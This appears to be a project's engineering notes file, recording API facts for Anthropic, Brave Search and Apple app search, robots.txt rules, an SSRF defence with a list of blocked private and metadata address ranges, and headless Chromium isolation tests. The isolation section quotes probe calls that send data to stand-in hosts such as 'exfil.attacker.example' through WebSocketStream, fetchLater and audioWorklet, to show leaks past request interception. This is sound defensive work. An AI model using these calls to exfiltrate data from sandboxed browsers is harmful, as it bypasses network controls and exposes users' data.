# Provider findings

Dated notes from the "look up, do not assume" reads. Prices and model ids change, so each entry carries its date and source. Constants in code are copied from the newest entry for that provider.

## Anthropic (model provider) - looked up 2026-12-10

Sources (fetched 2026-12-10):

- Models overview: https://platform.claude.com/docs/en/about-claude/models/overview.md
- Pricing: https://platform.claude.com/docs/en/about-claude/pricing.md
- Structured outputs: https://platform.claude.com/docs/en/build-with-claude/structured-outputs.md
- Claude API skill reference (cached copy dated 2026-11-03, used only for SDK call shapes): bundled `claude-api` skill, `typescript/claude-api/README.md` and `tool-use.md`.

### Claude Opus 5.5

- Model id: `claude-opus-5-5` (Claude Opus 5.5). The models overview says: "If you're unsure which model to use, start with Claude Opus 5.5 for most workloads." Same id on the Claude API; no date suffix.
- Was `DEFAULT_MODEL` in `src/providers/anthropic.ts` until 11 Dec 2026; now available with `--model claude-opus-5-5`. See "Choosing the model".
- Context 1M tokens, max output 128K tokens. Thinking is always on (adaptive); `thinking: {type: "disabled"}` returns a 400. Default effort is `medium`. Forced `tool_choice` (`any` / `tool`) returns a 400 on this model, which is why the structured-output route below is used rather than a forced tool call.
- Cheaper models listed on the same page, for a later cost decision (not chosen): `claude-sonnet-5-5` $2 / $10 per MTok, `claude-haiku-5-5` $0.10 / $0.50 per MTok (up to 100K-token prompts). Whether they classify as well as Opus 5.5 is unverified.

### Prices (USD per million tokens, standard Claude API, base rates)

| Model | Input | Output | Source |
|---|---|---|---|
| `claude-opus-5-5` | 4 | 20 | pricing page, "Model pricing" table |
| `claude-sonnet-5-5` | 2 | 10 | same |
| `claude-haiku-5-5` | 0.10 (0.50 over 100K tokens) | 0.50 (2.50 over 100K tokens) | same |

`MODEL_PRICES` in `src/providers/anthropic.ts` holds all three rows above. `PRICES` is the default model's row. Each request is priced on its own, because Haiku's tier depends on that request's prompt length.

### Choosing the model - added 2026-12-11

- **How to choose:** `--model <id>` on the CLI and on `benchmark/run.ts`, or `SBI_MODEL` in the environment. The flag wins over the variable. The default is `claude-haiku-5-5` (since 11 Dec 2026).
  - Why Haiku: five real runs on 11 Dec 2026 cost $0.105 to $0.124 each, model and search together. Opus 5.5's per-token prices are 40 times Haiku's base rates, so an Opus run is estimated at about $3.80 (no Opus run has been made). Haiku's judgement is weaker in places: in those runs it counted a printable inspection template as a direct rival.
  - Only the three ids in `MODEL_PRICES` are accepted, so no run is priced as the wrong model.
  - An unknown id exits 2 before any key is checked or call is made.
- **Recorded per run:** each report's `model` field, and so each benchmark `RunResult`, records the model used.
- **Haiku 5.5 and Sonnet 5.5 facts**, from the bundled `claude-api` skill (model table cached 2026-11-03, read 2026-12-11):
  - 1M context and 128K max output, so `max_tokens: 16000` fits.
  - Adaptive thinking is on by default. Haiku 5.5's default effort is `medium`, the same as Opus 5.5; Sonnet 5.5's default is `high`. The adapter sets no effort and no `thinking` field, so each model runs at its default.
  - Structured outputs (`output_config.format`) are listed for all models.
  - `web_search_20260318` needs Claude 4.6 or later, which both are, so the baseline's web search runs on them too.
  - Haiku 5.5 is $0.10 in and $0.50 out up to 100K prompt tokens, and $0.50 and $2.50 beyond.
- **Unverified:**
  - Whether Haiku's higher tier applies to the whole request or only to tokens past 100K. The adapter bills the whole request at the higher rate, which overstates rather than understates.
  - The skill's table is a cached copy, not cross-checked against the live pricing page.
  - Haiku 5.5 has been called for real: five runs on 11 Dec 2026, with structured outputs working. Sonnet 5.5 has never been called.

Not modelled in the cost figure, so the figure is a slight under-estimate if these ever apply: prompt caching (the tool does not use it), the Batch API discount (not used), the 1.1x multiplier for US-only inference (`inference_geo`, not set), and the extra input tokens that structured outputs add as a system prompt (these are counted, because `usage.input_tokens` from the response already includes them). Thinking tokens are billed as output tokens and arrive in `usage.output_tokens`.

### Structured-output route

- Route chosen: `output_config: { format: { type: "json_schema", schema } }` on `client.messages.create`. The reply is valid JSON matching the schema, in the text content block. The old `output_format` parameter is deprecated; `output_config.format` is current.
- The TypeScript SDK helper `zodOutputFormat(zodSchema)` from `@anthropic-ai/sdk/helpers/zod` builds that format object from a zod schema. The adapter passes it to `create()` and parses the reply text itself, so that the shared `withSchemaRetry` (parse, run the code-rule `validate`, retry once, then `SchemaError`) is the single place that decides what counts as a failure. Helpers strip constraints the API does not enforce (`minimum`, `maxLength` and similar) from the sent schema, which is why the reply is validated again locally against the original zod schema.
- Supported on `claude-opus-5-5` (listed on the structured outputs page). Schema limits from that page: no recursive schemas, no `oneOf` (use `anyOf`), objects need `additionalProperties: false`, array `minItems` only 0 or 1. The first request with a new schema is slower while the grammar compiles (cached 24 hours).
- Not used: forced tool use (400 on this model), and `fallbacks` / refusal fallback (needs the beta endpoint; a refused reply has no text, fails the schema, is retried once, and then the candidate is dropped and noted, as the design requires).
- Request shape used: `model`, `max_tokens: 16000` (thinking tokens count against it), `system`, one `user` message, `output_config.format`. Non-streaming, which the skill's guidance allows at about 16000 `max_tokens`.
- SDK: `@anthropic-ai/sdk` 1.20.0 installed on 2026-12-10 (`npm install`). Credentials come from `ANTHROPIC_API_KEY` only, passed to the client by `createAnthropicProvider`.

### Unverified

- Behaviour of structured outputs under zod 4 schemas with `.min()` / `.max()` constraints: the docs say helpers move them into field descriptions and the local parse enforces them; not exercised against the live API (no real call was made, by design).
- Whether `usage.input_tokens` already includes the structured-output system prompt: the docs say it "increases input tokens"; the adapter trusts `usage` as returned.
- The pricing page's own "for the most current pricing see claude.com/pricing" caveat: the figures above are from the docs page, not cross-checked against claude.com/pricing.

## Brave Search API (search provider) - looked up 2026-12-11

Sources (fetched 2026-12-11):

- Get started (endpoint, auth, parameters, response shape): https://api-dashboard.search.brave.com/app/documentation/web-search/get-started
- Query parameters: https://api-dashboard.search.brave.com/documentation/services/web-search/query-parameters
- Rate limiting: https://api-dashboard.search.brave.com/documentation/guides/rate-limiting
- Plans and prices: https://brave.com/search/api/
- Terms of service: https://api-dashboard.search.brave.com/documentation/resources/terms-of-service

### Search call accounting

`searchAll` counts only the web source's calls (the ones priced by the search provider's `usdPerCall`); App Store calls are free and appear only in `callsBySource`. The CLI computes `cost.searchUsd = searchCalls x usdPerCall` from `searchCalls` and does not sum `callsBySource`. Locked in by `test/search-step.test.ts`.

### Request and response

- Endpoint: `GET https://api.search.brave.com/res/v1/web/search` (a `POST` with a JSON body is also accepted; not used).
- Auth: header `X-Subscription-Token: <key>`. The adapter also sends `Accept: application/json`.
- Parameters used: `q` (search operators such as `site:` go inside it), `country` (2-character code, sent upper case as `GB`; the page's own example is `DE`), `search_lang=en` (the page's example is lower case `de`), `count` (max 20, default 20, fewer may be returned). `offset` is a zero-based page index, 0 to 9, not used.
- Response: `web.results[]` with `title`, `url`, `description`. `extra_snippets` (up to 5 more excerpts) exists on plans that include it; not used. `query.more_results_available` says whether a next page exists.
- `safesearch` defaults to `moderate`; left at the default.

### Rate limit and errors

- Response headers: `X-RateLimit-Limit`, `X-RateLimit-Policy`, `X-RateLimit-Remaining`, `X-RateLimit-Reset`. The adapter does not read them.
- HTTP 429 `RATE_LIMITED`: per-second limit exceeded, retry after about one second. HTTP 429 `QUOTA_LIMITED`: monthly quota used, do not retry until next month. HTTP 402 `CREDIT_EXHAUSTED` or `USAGE_LIMIT_EXCEEDED`: billing limits.
- In the adapter: 429 and 5xx are `retryable: true`, except a 429 whose body contains `QUOTA_LIMITED`; 401, 402 and other 4xx are `retryable: false`; a network error or timeout is status 0, retryable. The web source stops spending calls after a non-retryable failure and reports the source unavailable.

### Plans and price

| Plan | Price | Free credits | Rate limit |
|---|---|---|---|
| Search | $5 per 1,000 requests | $5 per month | 50 queries per second |
| Answers | $4 per 1,000 requests plus $5 per million tokens | $5 per month | 2 queries per second |
| Enterprise | custom | not stated | custom |

`BRAVE_USD_PER_CALL` in `src/providers/brave.ts` = `0.005` (the Search plan, $5 / 1,000). One query is one call. The pricing page's top banner also says "Up to $20 in free calls every month" beside the "$5 in free" credits on each plan; the page does not reconcile the two, so the free allowance is unverified. Credits are prepaid and applied automatically. The tool assumes the Search plan, because it is the one built for web results.

### Unverified

- Whether `GB` is accepted by `country` and what happens for an unsupported code: the parameters page gives no list of supported codes.
- The default for `search_lang` and the list of valid values.
- Free-plan limits (the rate-limit page describes none).
- No real call was made (no key available, by design); the adapter is tested only against a stubbed `fetch`.

## robots.txt handling and the `robots-parser` package - looked up 2026-12-11

Sources (fetched 2026-12-11):

- RFC 9309, Robots Exclusion Protocol: https://www.rfc-editor.org/rfc/rfc9309.html
- `robots-parser` 3.1.2 README and `index.d.ts`, read from the installed package (`npm install robots-parser`, 2026-12-11). Its README says it aims to comply with RFC 9309 and supports `User-agent`, `Allow`, `Disallow`, `Crawl-delay`, `Sitemap`, `*` and `$` wildcards. `isAllowed(url, ua)` returns `undefined` when the address does not belong to the robots.txt's origin.

Findings, and what `src/sources/robots.ts` does about each:

- Group matching: RFC 9309 section 2.2.1 says a crawler must match its product token case-insensitively and otherwise obey the `*` group. The code passes the product token (`someone-built-it`, the part of the User-Agent before the first `/` or space).
- robots.txt answers 4xx (section 2.3.1.3 "Unavailable"): the crawler may access any resource. The code treats this as allowed.
- robots.txt answers 5xx or cannot be reached (section 2.3.1.4 "Unreachable"): the RFC says the crawler "MUST assume complete disallow", and the code does (changed 11 Dec 2026). `robotsVerdict` in `src/sources/robots.ts` returns `unreadable`, and the page is listed under "What I could not check" as not opened because robots.txt could not be read. A 4xx still means no rules (section 2.3.1.3). Two cases still count as no rules: more than five redirects, which the RFC lets a crawler treat as unavailable, and a robots.txt on a private address, which is never requested because the page fetch refuses that address itself. Tested in `test/fetch.test.ts`.
- Redirects on robots.txt: the RFC says follow at least five; the code relies on `fetch` default redirect handling for robots.txt. Page fetches follow up to five redirects by hand and check robots.txt again on every hop.
- Size: the RFC says parse at least 500 KiB; the code reads the first 512 KiB.
- `Crawl-delay` is not honoured per host beyond the fixed 1 second between requests to a host (`src/limit.ts`, `mapLimit`). Unverified: whether any site sets a longer delay that matters at quick depth.

## Apple app search (the iTunes Search API) - looked up 2026-12-11

Sources (fetched 2026-12-11):

- Search API documentation (the old developer.apple.com library page answers 301 to this): https://performance-partners.apple.com/search-api
- Apple Media Services Terms and Conditions, last updated September 14, 2026 per the page: https://www.apple.com/legal/internet-services/itunes/us/terms.html
- The worldwide terms page https://www.apple.com/legal/internet-services/itunes/ww/ returned only navigation text when fetched, so the US page above was read instead. Other countries' terms were not read (unverified).

### Endpoint, parameters, rate limit

- Endpoint used: `GET https://itunes.apple.com/search`. The docs page shows this form in its examples; the endpoint host is taken from those examples.
- `term`: required, URL-encoded search text.
- `country`: two-letter store country code, ISO 3166-1 alpha-2; "the search uses the default store front for the specified country"; default `US`; the page's example is upper case. The code sends it upper case (`GB`). What happens for a code Apple has no store for is not documented (unverified).
- `media=software` and `entity=software`: the media types include `software`; the entities listed for it are `software`, `iPadSoftware`, `desktopSoftware`. The code sends both, to search iPhone apps only. iPad-only and Mac apps are not searched (a gap to report if it matters).
- `limit`: 1 to 200, default 50. The code asks for 10 per query, like the web source.
- `lang`: `en_us` (default) or `ja_jp`; not sent.
- Rate limit: "approximately 20 calls per minute (subject to change)". Apple suggests its Enterprise Partner Feed for heavier use and says large websites "should set up caching logic" for search and lookup requests. `src/sources/appstore.ts` keeps one call every 3 seconds (at most 20 in any 60 seconds), counted across `search()` calls on one source. The tool does not cache App Store search replies on disk (the page cache is for pages only), so the budget is spent per run: 8 to 12 queries use about 21 to 33 seconds of spacing, which counts against the "about 2 minutes" target for `quick`.
- Response: JSON with `resultCount` and `results[]`. The docs only show `trackId` and `trackViewUrl` in an example result (the key table lists neither, so their meaning is read from the example and from their names). The code needs only `trackId` (to `appStoreId`), `trackViewUrl` (to `url`), `trackName` (to `title`) and `description` (to a snippet of up to 300 characters); a result missing `trackId` or `trackViewUrl` is skipped. Price and `userRatingCount` are not read by this source; they come from the opened store page. Whether `trackName`, `description`, `price` and `userRatingCount` are documented keys: unverified, the docs page does not list them.
- Errors: the docs describe none. The source treats any non-2xx reply, a network error, a non-JSON body or a body without `results` as a failed call. 403 and 429 are treated as "throttled or refused, every later call would fail too": the source stops and reports `appstore: 403` or `appstore: 429`. Whether Apple really answers a throttled caller with 403 or 429 is from general experience, not from these docs (unverified).

### Unverified

- Behaviour for unknown `country` codes, and which countries have a store front.
- Real reply shape for software results (no real call was made, by design); the adapter and tests rely on the keys named above.
- Whether the 20 calls per minute is per IP address, per caller or global; the docs do not say.

## Where the idea text goes (privacy notice) - noted 2026-12-11

The first-run notice names every service that receives the idea or a search made from it. From the code (`src/cli.ts`, `src/sources/appstore.ts`): the model provider (Anthropic) gets the idea and page text; the search provider (Brave) gets each query, including the user's own wording; the App Store source sends the same queries to Apple's public search endpoint (`itunes.apple.com/search`). So the notice names "the Apple App Store search" too, which keeps "and to nobody else" true. Opened pages are fetched from the sites themselves and carry no idea text. The README's wording lists the same three recipients (four at `--depth full`, see below). This is derived from reading the code, not from a provider document.

## Network safety - decided 2026-12-11

The tool fetches addresses it did not choose: search results, links on opened pages, redirect targets, and each host's robots.txt. Any of them can point at this machine, the local network or a cloud metadata service (SSRF). This entry records how those fetches are kept to public internet hosts.

Sources (read 2026-12-11):

- Node.js `net.connect` / `socket.connect` options: https://nodejs.org/api/net.html (the `lookup` option, default `dns.lookup()`; with `autoSelectFamily` the `all` option passed to `lookup` is `true`, so a custom `lookup` must answer both the single-address and the list form).
- undici 7.30.5 `Client` / `Agent` docs, shipped in `node_modules/undici/docs/docs/api/` (`connect` is passed to `net.connect` / `tls.connect` by `lib/core/connect.js`, so `connect.lookup` reaches the socket) and `Fetch.md` (`dispatcher` is a per-request option of undici's fetch).
- Node 24.4.1 bundles undici 7.11.0 behind the global `fetch`; the project depends on `undici` ^7.30.5 for the `Agent` class. Node's docs do not publish the bundled undici's API, so the choice was checked by running it: a guarded request to a public host returned 200, and requests to loopback were refused with no connection made (`test/netguard.test.ts`, `test/fetch-ssrf.test.ts`).

### Choice

An undici `Agent` whose `connect.lookup` validates every resolved address, passed as `dispatcher` to the global `fetch` (`src/sources/netguard.ts`, `createGuardedFetch`). Reasons:

- The check happens at connection time on the address the socket will use, so DNS rebinding (a name that answers with a public address for a pre-check and a private one for the connection) cannot get round it. A pre-check by name, then a normal fetch, would leave that gap.
- `lookup` refuses the whole name when any one of its answers is non-public, which also covers a mixed answer.
- A socket to an IP literal never calls `lookup`, so literals are checked from the URL text before the request (`fetchRefusal`). Every redirect hop is checked the same way, because redirects are followed manually (`redirect: 'manual'`), one hop per call. robots.txt uses the same hop loop.
- The global `fetch` is still the function called (read at call time), so tests keep stubbing `fetch` or injecting `fetchImpl` and stay offline. `fetchImpl` stays injectable on `fetchPage` and `isAllowed`.
- Not chosen: resolving the name ourselves, then fetching by IP with a `Host` header (breaks TLS server-name checks and virtual hosts); a pre-flight `dns.lookup` (race with the real lookup); a proxy (not available on a laptop run).

### What counts as not public

IPv4: 0.0.0.0/8, 10/8, 100.64/10 (CGNAT), 127/8, 169.254/16 (link-local, including 169.254.169.254), 172.16/12, 192.0.0.0/24, 192.0.2/24, 192.88.99/24, 192.168/16, 198.18/15, 198.51.100/24, 203.0.113/24, and 224/4 up (multicast, reserved, broadcast). IPv6: anything outside global unicast 2000::/3 (so ::, ::1, fc00::/7, fe80::/10, fec0::/10, ff00::/8), plus 2001:db8::/32, Teredo 2001::/32, 2001:10::/28 and 2001:20::/28, 3fff::/20. IPv4-mapped (::ffff:a.b.c.d), NAT64 (64:ff9b::/96) and 6to4 (2002::/16) addresses are judged as the IPv4 address they carry. Host names `localhost`, `*.localhost`, `*.local` and `*.internal` are refused before any lookup. Candidates built from search results and page links also drop every IP literal (`hostRefusal`) and any scheme other than http and https. Each address dropped this way is also listed under "What I could not check" with the reason (`not opened: ...`), so the report never goes quiet about a hit it did not open.

### Behaviour

The benchmark scorer (`benchmark/score.ts`) and the link checker (`benchmark/check-links.ts`) use the same guarded fetch: the scorer follows redirects by hand and checks every hop, and a refusal is a failed check that is not retried; the link checker reports a refused address as status 0.

A refused page comes back as an empty `OpenedPage` with `status: 0` and `reason: 'not opened: address is not a public internet host'`, which `openCandidates` puts under "What I could not check". It never throws and is never cached. A refused or failed robots.txt fetch counts as allowed, as every robots fetch failure does; the page fetch itself is refused separately.

robots.txt is read as a stream with a byte counter: a body that reaches 512 KiB is cut there and the stream cancelled, whether or not a `Content-Length` was declared, and the rules in the first 512 KiB still apply (RFC 9309 asks parsers to read at least 500 KiB). A declared length over the cap is not used to skip the file, so an oversized robots.txt cannot turn its `Disallow` rules into "allowed".

### Unverified

- IPv6 behaviour of the real dispatcher was not exercised against a live IPv6 network; the address classification is unit-tested on addresses only.
- Proxies: undici's `Agent` ignores `HTTP(S)_PROXY`. If a user's network needs a proxy, fetches go direct and may fail; no proxy support was added.
- Report text: `&`, `<`, `>`, backslash, brackets, backtick, `*`, `_`, `|` and `~` are escaped, and only http and https addresses become links. The autolink triggers `://`, `www.` and `@` are backslash-escaped too, and C0 and C1 control characters (ESC, BEL), DEL and bidi controls (U+202A to U+202E, U+2066 to U+2069, U+061C, U+200E, U+200F) are removed, so a page cannot set the terminal title, clear the screen or reverse a name. Checked with `pandoc -f gfm` (pandoc 3.9, 2026-12-11), not against GitHub's own renderer. Secrets are removed from the report's data before it is rendered, so a key containing `_` or `*` is still caught.

## Headless browser isolation - looked up 2026-12-11

Goal: with `--browser`, Chromium itself never reaches the network. Every byte it receives should come through the Playwright route handler (`src/sources/browser.ts`), which fetches through the guarded fetch (see "Network safety" above). The route covers what Chromium's CDP Fetch domain reports; it does not cover every request Chromium can make (see "Observed in a real Chromium" below), so the launch switches are a second control, not a spare. The unit tests use a fake Playwright (`test/browser.test.ts`) and show what the module asks for. `test/browser-real.test.ts` runs a real Chromium and is skipped when none is installed; it has been run once, in the setup named below (2026-12-11).

Sources (fetched 2026-12-11):

- Playwright network docs: https://playwright.dev/docs/network ("Routes sit between the page and the browser's network stack"; `route.fulfill()` "answers it without touching the network"; "Proxy can be either set globally for the entire browser, or for each browser context individually").
- `browserContext.route`: https://playwright.dev/docs/api/class-browsercontext ("will not intercept requests intercepted by Service Worker"; "We recommend disabling Service Workers when using request interception by setting serviceWorkers to 'block'"; "Enabling routing disables http cache"). Neither this page nor https://playwright.dev/docs/api/class-route mentions proxies.
- `browserType.launch` `proxy` and `args`: https://playwright.dev/docs/api/class-browsertype ("Use custom browser args at your own risk, as some of them may break Playwright functionality"). `request.resourceType()`: https://playwright.dev/docs/api/class-request (document, stylesheet, image, media, font, script, texttrack, xhr, fetch, eventsource, websocket, manifest, beacon, ping, cspreport, other; no worker type).
- Playwright source, `main` branch as fetched 2026-12-11 (not pinned to the `^1.48.0` the package accepts, so a release in that range may differ):
  - https://github.com/microsoft/playwright/blob/main/packages/playwright-core/src/server/chromium/crNetworkManager.ts: interception is `Fetch.enable` with `patterns: [{ urlPattern: '*', requestStage: 'Request' }]`, `route.fulfill` is `Fetch.fulfillRequest` and `route.abort` is `Fetch.failRequest`.
  - https://github.com/microsoft/playwright/blob/main/packages/playwright-core/src/server/chromium/chromium.ts: a launch `proxy` becomes `--proxy-server=<server>`; `<-loopback>` is added to `--proxy-bypass-list` unless the bypass already names a loopback host or `PLAYWRIGHT_DISABLE_FORCED_CHROMIUM_PROXIED_LOOPBACK` is set; user `args` are appended after Playwright's own (`chromeArguments.push(...args)`).
  - https://github.com/microsoft/playwright/blob/main/packages/playwright-core/src/server/chromium/chromiumSwitches.ts: Playwright passes its own `--disable-features=...` (it does not include NetworkPrediction).
- Chromium source, `main` as fetched 2026-12-11 from the https://github.com/chromium/chromium mirror: `components/network_session_configurator/common/network_switch_list.h` (`disable-quic`, "Disables the QUIC protocol."), `content/public/common/content_switches.cc` (`force-webrtc-ip-handling-policy`, "Override WebRTC IP handling policy ..."), `third_party/blink/common/peerconnection/webrtc_ip_handling_policy.cc` (`kWebRTCIPHandlingDisableNonProxiedUdp = "disable_non_proxied_udp"`), `chrome/browser/preloading/preloading_prefs.cc` (`prefs::kNetworkPredictionOptions`).
- Chromium DNS prefetching design doc: https://www.chromium.org/developers/design-documents/dns-prefetching/ ("Chromium's implementation of DNS prefetching does not use the browser's network stack at all"; it names no command-line switch and says nothing about proxies).

### Findings

1. Route interception with a proxy set. The Playwright docs do not say in words that `route` still applies when a proxy is set, nor that a fulfilled route never touches the proxy. The source shows why it should: interception is a CDP `Fetch.requestPaused` at the request stage, which is before the request is sent, and `fulfill` and `abort` answer it without a network request. Proxy settings are applied by Chromium's network stack (`--proxy-server`), which a fulfilled or aborted request never reaches. This is an inference from the source, not a documented guarantee and not observed.
2. Fail closed. The browser is launched with `proxy: { server: 'http://proxy.invalid:9' }`, `--proxy-bypass-list=<-loopback>` and `--host-resolver-rules=MAP * ~NOTFOUND`. Playwright adds `<-loopback>` itself for a launch proxy (above); the explicit argument is kept so the code does not depend on that. No context passes its own `proxy`, since a context proxy replaces the launch proxy. A request the route misses is meant to fail at the resolver. Observed, see "Observed in a real Chromium". The previous commit (4d2c010) used the proxy `http://127.0.0.1:9` and no resolver rule; that depended on nothing listening on that port, and was replaced.
3. Switches closing paths the route cannot see.
   - `--disable-quic`: confirmed to exist (source above).
   - `--force-webrtc-ip-handling-policy=disable_non_proxied_udp`: both names confirmed (source above). Its effect (WebRTC uses UDP only through a proxy that supports it) is from a search-result summary of Samsung's policy page (https://developer.samsung.com/browser/policy/web-rtc-ip-handling.html, page not opened), not checked against Chromium here.
   - `--dns-prefetch-disable`: **unverified**. It was not found in `chrome/common/chrome_switches.h` or `content/public/common/content_switches.{h,cc}` on `main`; a 2010 code review (https://codereview.chromium.org/3050016) shows only `kDisablePrefetch`. Chromium ignores a switch it does not know, so passing it is harmless, but it is not relied on.
   - Disabling NetworkPrediction through `--disable-features`: **not done, unverified**. In current Chromium `NetworkPrediction` appears as a profile preference (`kNetworkPredictionOptions`), and the name was not found among the feature definitions in `chrome/common/chrome_features.cc`, `content/public/common/content_features.cc`, `net/base/features.cc` or `services/network/public/cpp/features.cc`. A `--disable-features` of our own would also come after Playwright's and could replace its list, so none is added.
   - `--host-resolver-rules=MAP * ~NOTFOUND`: observed to work in the build named below (NetLog). Switch name from Chromium's documented command-line switches; not looked up in source here.
   - Resource hints (`preconnect`, `dns-prefetch`): no confirmed switch is used; they rest on the resolver rule alone, and no resource hint was probed. Unverified.
4. Workers and other APIs. `serviceWorkers: 'block'` was already set. The init script removes `Worker`, `SharedWorker`, `RTCPeerConnection`, `webkitRTCPeerConnection`, `WebTransport`, `WebSocketStream` and `fetchLater` (read-only, `undefined`), and sets `audioWorklet` to a read-only `undefined` on `BaseAudioContext`, `AudioContext` and `OfflineAudioContext`. The route aborts resource types `worker`, `sharedworker` and `serviceworker`. Playwright's documented resource types contain none of those, so that abort may never fire (unverified); the init script is the working measure. A script in an `<iframe sandbox>` or a frame the init script does not reach was not tested.
5. `javaScriptEnabled` stays on: pages that need scripts are the reason for the browser.

### Observed in a real Chromium - 2026-12-11

Setup: Playwright 1.59.1 (`playwright-core`) with Chromium headless shell build 1208, macOS arm64, `src/sources/browser.ts` as in this commit, a Chromium NetLog (`--log-net-log`, capture mode Everything) added to the launch arguments, pages answered by a fake guarded fetch. Evidence below is NetLog events; a "URL_REQUEST" is a `URL_REQUEST_START_JOB` event with that `url`.

- Route bypass, with the previous commit 4d2c010 (proxy `http://127.0.0.1:9`, no resolver rule). A page script called `new WebSocketStream('wss://ws.attacker.example:4443/s')`, `fetchLater('https://exfil.attacker.example:8443/later', { activateAfter: 0 })` and `new AudioContext().audioWorklet.addModule('https://aw.attacker.example/aw.js')`. The NetLog has a URL_REQUEST for each. The fake guarded fetch saw only `https://spa.example/robots.txt` and `https://spa.example/`, so the route never saw them. The init script did not remove these APIs then. `routeWebSocket` replaces `window.WebSocket` inside the page, so it does not touch `WebSocketStream`.
- What stopped them then. With nothing listening on 127.0.0.1:9: `TCP_CONNECT_ATTEMPT 127.0.0.1:9`, `os_error 61` (refused), and no connection to the page's hosts. A raw launch with the same arguments and a probe of the three APIs plus `fetch('http://192.168.1.1/x')` made 4 `TCP_CONNECT` events to `127.0.0.1:9`. Requests to hosts the page chose were therefore sent to the proxy at 127.0.0.1:9, where whatever listens on that port would have received them (the reviewer's run: with a canary listener on the proxy port it received `CONNECT x.example:<port>` for all three APIs; that listener run was not repeated here: UNVERIFIED by me). So fail-closed depended on nothing listening there.
- With this commit's launch arguments (`--host-resolver-rules=MAP * ~NOTFOUND`, proxy `http://proxy.invalid:9`) and no init script (`test/browser-real.test.ts`, second test): the same probe made 0 `TCP_CONNECT` and 0 `TCP_CONNECT_ATTEMPT` events. Every `HOST_RESOLVER_MANAGER_REQUEST` host was `~NOTFOUND` (`https://~notfound:8443` for fetchLater, `https://~notfound` for the worklet, `~NOTFOUND:9` for the proxy). The only `UDP_CONNECT` was to `[2001:4860:4860::8888]:443`, Chromium's own IPv6 reachability check (`HOST_RESOLVER_MANAGER_IPV6_REACHABILITY_CHECK`; a UDP connect sends no packet). A second probe with fetches to `http://127.0.0.1:8081/y`, `http://localhost:8082/z` and `http://[::1]:8083/v` also gave 0 TCP connects and only `~notfound` resolver hosts. A request to a plain host name (`http://intranet/`) was in the probe, but no URL_REQUEST for it appeared in the log, so it is not confirmed.
- With the module as shipped (init script on), the same page gets a `TypeError` from `WebSocketStream`, `fetchLater` and `audioWorklet.addModule` and the NetLog has no URL_REQUEST outside what the route saw (`test/browser-real.test.ts`, first test).
- Ordinary routed pages still load through `proxy.invalid` (the first test reads a rendered page).
- The reverse check: with the old values put back temporarily (proxy `127.0.0.1:9`, no resolver rule, the three APIs not removed), both real-Chromium tests fail (the second with 8 `TCP_CONNECT` and `TCP_CONNECT_ATTEMPT` events).

### Unverified

- Anything above on a Playwright or Chromium build other than the one named (the accepted range is `^1.48.0`), and on Linux or Windows.
- That the three APIs found are all of them. They were found by probing a few; a full audit of what Chromium requests outside CDP Fetch was not done.
- That a page listener on the proxy port would have received `CONNECT` lines (reported by the reviewer, not run here).
- `--dns-prefetch-disable`, NetworkPrediction and resource hints (`preconnect`, `dns-prefetch`): nothing was probed.
- That the worker-script abort ever matches a request.
- That the init script runs before every page script in every frame, including `about:blank` and srcdoc frames.

## Anthropic server-side web search tool (plain-search baseline) - looked up 2026-12-11

Sources (fetched 2026-12-11):

- Web search tool: https://platform.claude.com/docs/en/agents-and-tools/tool-use/web-search-tool.md
- Server tools (`server_tool_use`, `pause_turn`, `allowed_callers`): https://platform.claude.com/docs/en/agents-and-tools/tool-use/server-tools.md
- Pricing, "Web search tool": https://platform.claude.com/docs/en/about-claude/pricing.md
- Structured outputs, "Feature compatibility": https://platform.claude.com/docs/en/build-with-claude/structured-outputs.md
- Bundled `claude-api` skill (TypeScript README and `shared/tool-use-concepts.md`), used for the tool object shape. Its cached model table is dated 2026-11-03.
- SDK types read from the installed `@anthropic-ai/sdk` 1.20.0 (`WebSearchTool20260318`, `Usage.server_tool_use.web_search_requests`, `CitationsWebSearchResultLocation`).

### Tool name, versions, price

- Tool `name`: `web_search`. Three versions exist: `web_search_20250305` (basic), `web_search_20260209` (adds dynamic filtering, where the model writes code to filter results before they reach the context window), `web_search_20260318` (adds `response_inclusion`). Used: `web_search_20260318`, the newest (`WEB_SEARCH_TOOL_TYPE` in `src/providers/anthropic.ts`).
- `claude-opus-5-5` is on the page's supported-model list.
- Price, on the Claude API: "$10 USD per 1,000 searches, plus standard token costs for search-generated content" (pricing page and tool page, same sentence). So **$0.01 per search**, `WEB_SEARCH_USD_PER_SEARCH`. Search results count as input tokens, "both while Claude keeps searching within a turn and in later conversation turns". "A web search that fails with an error is not billed." Each search counts as one use regardless of the number of results.
- Searches billed are reported in `usage.server_tool_use.web_search_requests`. The adapter sums that field over every request of a call. Whether a search that returns no results is counted there is not stated (unverified); the docs say only that it returns an empty list rather than an error.
- Web fetch has no additional charge beyond tokens. Code execution is free when used with `web_search_20260209` or later. Neither is used.
- Parameters used: `max_uses` (10, `WEB_SEARCH_MAX_USES`; "Failed searches count against the limit"; the page says single-fact queries typically use 1-3 searches and comparative research 10 or more), `allowed_callers: ["direct"]`. Parameters not used: `allowed_domains` / `blocked_domains` (one of the two, never both), `user_location`, `response_inclusion`.
- Search fee bound: `max_uses` limits the searches of one request. A call is one request plus up to 5 continuations (`WEB_SEARCH_MAX_CONTINUATIONS`), so up to 6 billed requests. If `max_uses` counts across continuations (what the page says for searches "from earlier requests in a turn"; see Unverified), a call costs at most 10 x $0.01 = $0.10 in search fees and 150 runs (50 cases x 3 repeats) at most $15.00. If it applies per request, the worst case is 6 x $0.10 = $0.60 per call and $90.00 for 150 runs. **Unverified**: neither figure is a confirmed cap, and the adapter does not enforce one. Token cost is on top (not estimated here). The 5-case trial's per-run cost output is the real check.

### `allowed_callers` and dynamic filtering

On `web_search_20260209` and later, `allowed_callers` defaults to `["code_execution_20260120"]`: search runs from inside code execution, which the API provisions itself, and result blocks nest under the code execution call. The baseline sets `["direct"]` instead, so Claude calls search itself, the response holds plain `server_tool_use` and `web_search_tool_result` blocks, and the tool stays eligible for zero data retention (the docs say `_20260209` and later are not ZDR-eligible by default because of dynamic filtering). "Plain search" is the point of the baseline. Dynamic filtering would also change what the baseline measures.

### Response shape the adapter reads

- Blocks, in order: `text` (Claude saying it will search), `server_tool_use` (`name: "web_search"`, `input.query`), `web_search_tool_result` (`content` is a list of `web_search_result` with `url`, `title`, `page_age`, `encrypted_content`), then `text` blocks whose `citations` hold `web_search_result_location` (`url`, `title`, `cited_text` up to 150 characters, `encrypted_index`).
- Errors do not raise: a failed search is a 200 with `content` as a single `web_search_tool_result_error` object (`too_many_requests`, `invalid_tool_input`, `max_uses_exceeded`, `query_too_long`, `request_too_large`, `unavailable`). The adapter skips a non-list `content`.
